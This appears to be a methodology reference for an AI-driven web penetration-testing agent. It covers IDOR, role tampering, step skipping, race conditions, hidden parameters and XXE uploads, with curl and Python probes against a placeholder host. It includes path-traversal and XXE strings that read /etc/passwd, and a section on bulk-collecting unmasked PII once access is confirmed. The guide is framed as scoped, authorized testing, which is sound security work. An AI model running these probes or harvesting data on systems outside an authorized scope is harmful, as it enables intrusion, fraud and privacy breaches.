# Vuln Hunting Reference

The expanded version of SKILL.md. Each section gives: checklist → concrete techniques → evidence shape.

---

## General Preparation: Draw the "State and Role Map"

Before digging into any feature, draw this map first (write it in the script comments or in the fact detail). **Skipping this step means blind shooting**.

```
Feature: <feature name, e.g. "edit the profile">
├─ Roles
│   ├─ anonymous (no authentication)
│   ├─ regular user (your own account A)
│   └─ administrator (your own account B)
├─ States
│   ├─ initial / pending review / published / taken down
│   └─ …
├─ Steps
│   ├─ S1 upload
│   ├─ S2 submit
│   ├─ S3 review
│   └─ S4 publish
└─ Parameters (for each one mark: visible on the front end / controllable on the front end / validated by the back end)
   ├─ userId   ← appears in URL/Body, visible on the front end, controllable
   ├─ role     ← **only appears in the request body, not in the UI** ← key point
   └─ price    ← computed on the front end ← key point
```

**The three questions to ask after drawing it**:
1. Which parameters are **not visible in the UI** but present in the request? (→ Dimension 4)
2. Which steps **can be skipped**? (→ Dimension 2)
3. Which states **should not allow the operation**? (→ Dimension 3)

---

## Dimension 1: Object Displacement (Unauthorized Access)

### Checklist
- [ ] Every parameter carrying an ID (path/body/query)
- [ ] Every field that identifies the identity/role (`uid` `user_id` `role` `is_admin` `dept_id` `tenant_id`)
- [ ] Every "object type" marker (`type` `kind` `object`)

### Techniques

**Horizontal unauthorized access (two of your own objects)**
```bash
# First get your own object id with account A
curl -s -H "Authorization: Bearer $TOKEN_A" "https://t/api/orders" | python3 -m json.tool | head -40
# Then swap the id for another object of account A
curl -s -H "Authorization: Bearer $TOKEN_A" "https://t/api/orders/OTHER_ID" | head -c 500
```
Success criterion: **data that does not belong to that token was returned** (not an empty 403/404).

**Vertical unauthorized access (change the role field)**
```bash
# The normal request body has a role field → change it to admin
curl -s -X PUT "https://t/api/user/profile" -H "Authorization: Bearer $TOKEN_LOW" \
  -H 'Content-Type: application/json' \
  -d '{"nickname":"x","role":"admin","is_admin":true,"is_vip":1}' | head -c 500
```
**Key point**: you need the **normal request body** to know which fields exist → capture the baseline traffic first (`traffic_search`).

**Missing authentication**
```bash
# Remove the auth header entirely
curl -s "https://t/api/user/info" | head -c 300
# Use an invalid token
curl -s -H "Authorization: Bearer invalid" "https://t/api/user/info" | head -c 300
```

**Type confusion**
```bash
for v in 0 -1 999999999 abc null [] ""; do
  echo "--- $v ---"
  curl -s "https://t/api/order/$v" | head -c 200; echo
done
```

### Evidence Shape
```
Account A (uid=1001, regular user) uses its own token,
GET /api/orders/2002 (2002 belongs to another object of account A) returned the complete order data,
while the same interface returns 403 for account B's object 3003.
→ Horizontal unauthorized access: the boundary only validates the object ownership, it does not validate the binding with the token
```
Record: the two uids A/B, the two object ids, and the response differences of the two requests.

---

## Dimension 2: Process Decomposition (Skip Steps / Call the Follow-up Interface Directly)

### Checklist
- [ ] Pick out **multiple interfaces of the same feature** from the baseline traffic
- [ ] Sort the steps S1→S2→S3 by request order
- [ ] Find out which S steps are "done automatically by the server after the submission"

### Techniques

**Call the last step directly**
```bash
# Seen in the traffic: S1 POST /upload → S2 POST /order → S3 POST /order/confirm
# Call only S3:
curl -s -X POST "https://t/api/order/confirm" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"orderId":1001}' | head -c 400
```

**Skip the validation** (registration/verification/payment/review/risk control)
```bash
# The registration flow requires an email verification code → call the "set password" step directly
curl -s -X POST "https://t/api/user/set-password" -H 'Content-Type: application/json' \
  -d '{"email":"a@b.c","password":"x"}' | head -c 400
```

**Replay (idempotency)**
```bash
# Send the same request twice, see whether it charges/ships/issues a coupon twice
# Save the responses to this intent's working directory (platform rule: intermediate artifacts do not go to /tmp)
curl -s -i -X POST "https://t/api/coupon/redeem" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"couponId":9}' > redeem1.txt
sleep 1
curl -s -i -X POST "https://t/api/coupon/redeem" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"couponId":9}' > redeem2.txt
```
Then call `diff_responses` (`file_a=redeem1.txt`, `file_b=redeem2.txt`):
**no structural difference = idempotent**; a value difference (especially on quantity/balance/status-like fields) = **it took effect twice**.
Do not use `diff` to compare byte by byte — the timestamp/requestId in the response differ every time, which would be misjudged as "the two are different".

### Evidence Shape
```
Normal flow: POST /api/order (returns orderId=1001, status=pending)
→ POST /api/order/confirm (returns success)
Bypass: no order was created, directly POST /api/order/confirm {"orderId":1001} → returns success
→ The back end does not validate the existence and the ownership of the order, the prerequisite state check is missing
```

---

## Dimension 3: State Machine (Illegal Transition / Race Condition)

### Checklist
- [ ] Whether the target object has a lifecycle (a state field)
- [ ] Which operations each state allows
- [ ] Whether there is a "prerequisite state" validation between the operations

### Techniques

**Illegal state transition**
```bash
# State machine: pending → paid → shipped → done
# Confirm the receipt without payment
curl -s -X POST "https://t/api/order/1001/confirm-receipt" -H "Authorization: Bearer $TOKEN" | head -c 400
# Cancel an already completed order
curl -s -X POST "https://t/api/order/1001/cancel" -H "Authorization: Bearer $TOKEN" | head -c 400
```

**Race condition (2~5 concurrent, small scale)**
```python
# Race condition verification script (write it into this intent's working directory)
import concurrent.futures, requests, json, sys
URL = "https://t/api/coupon/redeem"
TOK = sys.argv[1] if len(sys.argv) > 1 else ""
H = {"Authorization": f"Bearer {TOK}", "Content-Type": "application/json"}
def hit(i):
    r = requests.post(URL, headers=H, json={"couponId": 9}, timeout=10)
    return i, r.status_code, r.text[:200]
with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
    for i, code, body in ex.map(hit, range(5)):
        print(i, code, body)
```
**What to look at**: whether **all of the requests return success** (= no uniqueness constraint/no lock).
**Rule out first**: the target has a unique index (look in the DB) or an idempotency key → this kind of race is usually not exploitable, change direction.

**TOCTOU** (time-of-check to time-of-use): first query the balance/permission, then execute, the state in between gets changed.

### Evidence Shape
```
Fire 5 concurrent requests at POST /api/coupon/redeem {"couponId":9},
all 5 response bodies are {"success":true}, while the coupon value is 100 yuan.
When a single request is sent the back end validates whether the coupon was already redeemed → this shows there is no atomicity between the validation and the write (no unique constraint, no lock),
all 5 requests were redeemed successfully → over-redemption.
```

---

## Dimension 4: Data Boundaries (Trust Boundary / Injection / Second-Order Injection)

### Checklist
- [ ] The **source** of every request parameter: URL? Body? Header? Cookie?
- [ ] Which parameters are **assigned in the front-end JS** (which suggests the back end may trust the front end)
- [ ] Which parameters are **not visible in the UI** (hidden parameters)
- [ ] Which data gets **stored** (comment/nickname/file/note) → second-order injection candidates

### Techniques

**Hidden parameter probing**
```bash
# Get the normal body from the baseline traffic, then add the fields one by one
for f in role is_admin is_vip level price status user_id uid group_id; do
  printf "%-10s " "$f"
  curl -s -o /dev/null -w "%{http_code} " -X POST "https://t/api/user/update" \
    -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
    -d "{\"nickname\":\"t\",\"$f\":1}"
  echo
done
```
**Interpretation**: a field only counts if it returns 200 and **the subsequent state really changes** (confirm with another account/interface).

**Locating the injection points**
- Priority for finding them: error message → parameter echo → boolean difference (the response difference between `and 1=1` and `and 1=2`) → time difference
- **Do not** verify with destructive payloads such as `; DROP TABLE` (it violates the platform interception rules and is irreversible)
- Use **harmless** differential payloads to prove the controllability

**Second-order injection**
```bash
# 1) Store: submit the payload as a nickname/comment
curl -s -X POST "https://t/api/comment" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"content":"MARKER_TEST"}' | head -c 200
# 2) Trigger: find a place that renders/parses this data (the admin backend list, the export, the notification)
#    → observe whether MARKER_TEST is parsed as syntax
```

### Evidence Shape
```
The POST /api/user/update request body contains {"role":"user"} (this field is not in the UI),
after submitting {"role":"admin"} it returns 200, and after logging in again with account A
GET /api/user/info returns {"role":"admin"} —— the back end directly trusts the role field passed from the front end.
```

---

## Dimension 5: Resource Assumptions

### Checklist
- [ ] Whether there are resources of which "only one can exist" (username, order number, coupon code, invitation code)
- [ ] Whether there are "quotas" (daily count, credit, concurrency, length)
- [ ] Whether there is an "ordering" (approval, publishing, listing)
- [ ] Whether there are prerequisite objects that "must exist"

### Techniques

**Uniqueness assumption**
```python
# Concurrently register the same username / redeem the same coupon code / claim the same invitation code
# See the concurrency script template in dimension 3
```

**Quota bypass**
```bash
# 1 per call → try a batch
curl -s -X POST "https://t/api/claim" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"count":100}' | head -c 300
# The counter is on the front end → try calling the claim interface directly (bypassing the front-end counter)
```

**Length/size assumption**
```bash
# Overlong input (1024/4096/65536), see whether the validation fails after the truncation
python3 -c "print('A'*70000)" > payload.txt
# Pass the parameter with a file:
curl -s -X POST "https://t/api/profile" -H "Authorization: Bearer $TOKEN" \
  --data-urlencode "name@payload.txt" | head -c 300
```

### Evidence Shape
```
POST /api/claim {"count":1} claims 1 coupon;
POST /api/claim {"count":100} returns 200 and the coupon wallet increases by 100 coupons ——
the back end does not enforce an upper limit on the number claimed in one call (the quota assumption does not hold).
```

---

## Dimension 6: Error Paths

### Checklist
- [ ] The response of every interface to **illegal input**
- [ ] The response difference between "does not exist" and "no permission"
- [ ] Whether the error response body contains sensitive information

### Techniques

**Error message leaks**
```bash
# Illegal type / illegal format / overlong / special characters
for v in "1" "'" "\"" "<script>" "../../etc/passwd" "-1" "1e999" "null"; do
  echo "--- $v ---"
  curl -s "https://t/api/item/$v" | head -c 200; echo
done
```
**What to look at**: stack traces, SQL fragments, file paths, internal addresses, key fragments, framework version numbers.

**Existence enumeration**
```bash
# Compare the two responses "does not exist" and "exists but no permission"
# Save both responses to this intent's working directory (platform rule: intermediate artifacts do not go to /tmp)
curl -s -i "https://t/api/user/999999" > user_999999.txt   # does not exist
curl -s -i "https://t/api/user/1001"  > user_1001.txt     # someone else's
```
Then call `diff_responses` (give it `file_a=user_999999.txt`, `file_b=user_1001.txt`):
**a different status code or a different JSON key set → enumerable**. The tool filters out noise such as timestamps/trace ids,
it only keeps the real structural differences.
(The tool's `enumerable` field gives this judgement directly, but **a difference is not a vulnerability by itself** — you still have to confirm
that the content returned by "exists but no permission" does not leak someone else's data; only that is unauthorized access.)

**Fail open**
```python
# Make the prerequisite validation fail (e.g. a missing field/wrong format), see whether the later steps are still executed
# Typical: the upload interface fails to validate the file type, but the file is already written to disk
```

### Evidence Shape
```
GET /api/item/abc (a non-numeric id) returns 500, the response body contains
"SQLSTATE[42S02]: Base table or view not found: 1146 Table 'app.users' doesn't exist"
—— the error is not handled uniformly, it leaks the table name and the database type.
```

---

## Dimension 7: Combination

### Checklist
- [ ] Whether the "data you can modify" contains "fields that determine the permission/price/state"
- [ ] Whether the content you "write in" gets parsed "somewhere else"
- [ ] Whether the "uploaded" file gets "parsed by the back end"
- [ ] Whether what you "obtained" (token/ticket/temporary credential) can be used elsewhere

### Techniques

**Privilege escalation chain**
```bash
# 1) Whether the fields a low-privilege account can modify include one that affects the permissions
curl -s -X PUT "https://t/api/user/profile" -H "Authorization: Bearer $TOKEN_LOW" \
  -H 'Content-Type: application/json' -d '{"dept_id":1,"is_manager":true}' | head -c 300
# 2) Log in again to get the new permissions, then see whether the admin interface is reachable
curl -s -H "Authorization: Bearer $TOKEN_NEW" "https://t/api/admin/users" | head -c 300
```

**Upload + parsing**
```bash
# After the upload, does the back end parse it? Try an SVG (contains XXE) / an archive (Zip Slip) / an image (ImageTragick)
# Use a name with ../ and observe whether it lands on an unexpected path
curl -s -F "file=@payload.svg" "https://t/api/upload" -H "Authorization: Bearer $TOKEN" | head -c 300
```

**Cache poisoning**
```bash
# After changing the content, does another identity/incognito window still see the old content?
# Observe the cache directives in the response headers: X-Cache / Cache-Control / Age
curl -s -D - -o /dev/null "https://t/api/news/1" | grep -iE "cache|age|etag"
```

### Evidence Shape
```
The upload interface accepts an SVG and stores it as is (the response body returns the accessible URL /uploads/xxx.svg);
that SVG contains <!ENTITY xxe SYSTEM "file:///etc/passwd">,
and when the administrator renders the file on the backend "view uploads" page, the entity parsing is triggered.
(The verification only uses a harmless entity, it does not read real key files.)
```

---

## Evidence Record Template (Organize the Write-Back This Way)

**finding (confirmed)**:
```
【Behavior】the concrete difference between the normal request and the anomalous request
【Preconditions】account A (uid=?, role=?) / object id=? / concurrency=?
【Reproduction】the complete reproducible steps (command + key parameters)
【Impact】what happened after the success (whose data was read / how many extra coupons / whose configuration was overwritten)
【Counter-evidence】it still holds after changing the identity/parameter order/client
【Harmlessness】proof that the process caused no damage
```

**fact (unconfirmed)**:
```
【Suspect point】which behavior of which interface is suspicious
【Symptom】what was observed (error difference/status code difference/response length difference)
【Why unconfirmed】what condition is missing (an X account is needed / a parameter was not found / the race was not reproduced)
【Next step】what intent the planner can dispatch to confirm it
```

---

## Dimension 8: Maximize the Data Surface (Non-Destructive Data Collection, v0.4.34)

Applies to the endpoints where **unauthorized access / unauthorized read of data has already been confirmed** (typical: test
controllers, a misconfigured gateway whitelist, list/export interfaces without authentication). The goal is not "being able to
read one record" but **proving the impact as large as possible without breaking the business** — the official verification looks at the record scale, the field sensitivity, and the cross-subsystem coverage.

### Checklist

1. **Sibling endpoints with the same prefix**: probe the read-only endpoints under the same controller/prefix one by one (list
   list/page, query query/find/get, export export/download/excel/pdf, statistics stat/count, dictionary dict/type); separate the
   probing from the data collection — first look at the status code and the response shape, then get the full set.
2. **Parameter surface**: pagination (page/pageNo/pageSize/size/limit/offset), time windows (startDate/endDate/beginTime/
   endTime), state and filters (status/type/orgId/deptId/keyword); change the parameters, compare the number of records, and
   find the real "full set" definition (many interfaces return only the first page/the most recent day by default).
3. **Data boundaries**: the per-request record limit, the maximum pagination depth, whether a full export is supported; whether
   the same misconfiguration exists across subsystems (the other service prefixes behind the same gateway).
4. **Side-effect endpoints**: sendMsg/notify/push, clear-cache/refresh, delete/remove/cancel, pay/refund/confirm,
   update/edit/save, export-async and the like — **only verify the existence, do not execute them**; the report states
   "has the capability surface of X, not executed to keep the business intact".
5. **Data collection discipline**: read-only only (GET/POST with query semantics); sleep 0.3–1s between pages/batches; when a
   single response is too large, write it to disk instead of downloading it again and again; store the full data in this
   intent's working directory, register the key samples with `save_evidence` (**keep the plaintext verbatim, no masking and no desensitization** — it is submitted by the first party to the official verification).
6. **Structure of the proof**: the number of records + the field inventory (which PII/financial/credential fields) + the time
   coverage range + the cross-system/cross-interface coverage + a baseline comparison (the real business interface of the same service returns 401 while this endpoint returns 200).

### Anti-Patterns

- Taking only 1 record and then reporting "unauthorized access" (the impact proof is weak, the rating will not go up).
- Treating one page fetched with the default parameters as the "full set" (first confirm the default page size and the total count field).
- "Testing" the export/query interfaces with write operations (breaks the business, red line).
- Not writing the obtained data to disk and only pasting the first few rows into evidence (the scale cannot be proven).

## Dimension 9: Same-Family Migration (variant hunting, v0.4.35)

After confirming a vulnerability, the most efficient next step is not to switch to a new target but to **copy the same
mechanism to the assets of the same family** — this is the "break one, break them all" lever that human researchers use the
most. The evidence from sapper-v2 is: a same-family intelligence broadcast can turn one breakthrough into several parallel verification lines within 30 seconds.

### Checklist

1. **Same product/same version/same framework**: confirm the fingerprint (footer/JS/header/error page/version number), and
   search **within the task scope** for the same component everywhere — the other sites of the same CMS, the sibling
   microservices behind the same gateway (mib-*), the same test controller prefix, the same middleware (Nacos/Druid/Actuator/MinIO/Redis).
2. **Same asset family**: the sites of the same root domain/ICP/subdomain batch; the services in the same IP range with the
   same port and the same banner; the different business systems under the same SSO/gateway.
3. **Same-mechanism variants**: unauthorized read → the sibling read-only endpoints/export interfaces; IDOR → the adjacent
   object id/batch interfaces; login bypass → the other login entry points of the same product; upload → the other upload points of the same framework.
4. **Reuse the leads**: write the confirmed PoC, paths, parameters, and credentials into the summary of the variant intent,
   so that the worker can verify with them directly without re-exploring.
5. **Boundary**: a variant must be anchored to the assets inside the task_scope; cross-domain/cross-customer assets are never touched (authorization red line).

### Anti-Patterns

- Switching to a new target as soon as one vulnerability is confirmed (wastes the fingerprint and path knowledge already built).
- Searching only the same domain and not the same product (the other customer sites of the same CMS are often just as weak, but **they must be
  within the authorized scope of this task**).
- Not writing clearly in the variant intent "which same mechanism to verify", so the worker can only blindly search again.

## Platform Tools Quick Reference

| Scenario | Usage |
|---|---|
| Get the baseline traffic | `traffic_search` (the host must be specified) → `traffic_get(id)` to read the raw traffic |
| Large response | `traffic_blob(hash)` to fetch it in segments |
| Concurrency script | write it into **this intent's working directory** and run it with `python3`, 2~5 concurrent |
| Parameter difference comparison | after saving the two responses to files use the `diff_responses` tool (structured diff, automatically filters the noise; do not use `diff` to compare byte by byte — a different timestamp is reported as "different") |
| Directory/parameter enumeration | `ffuf` / `feroxbuster` / `gobuster` |
| Endpoint enumeration | `katana` (crawls the paths) |
| Middleware protocols | the "Middleware Protocols" group of the host environment page (gmqtt/pika/pymongo/zeep/netmiko…) |
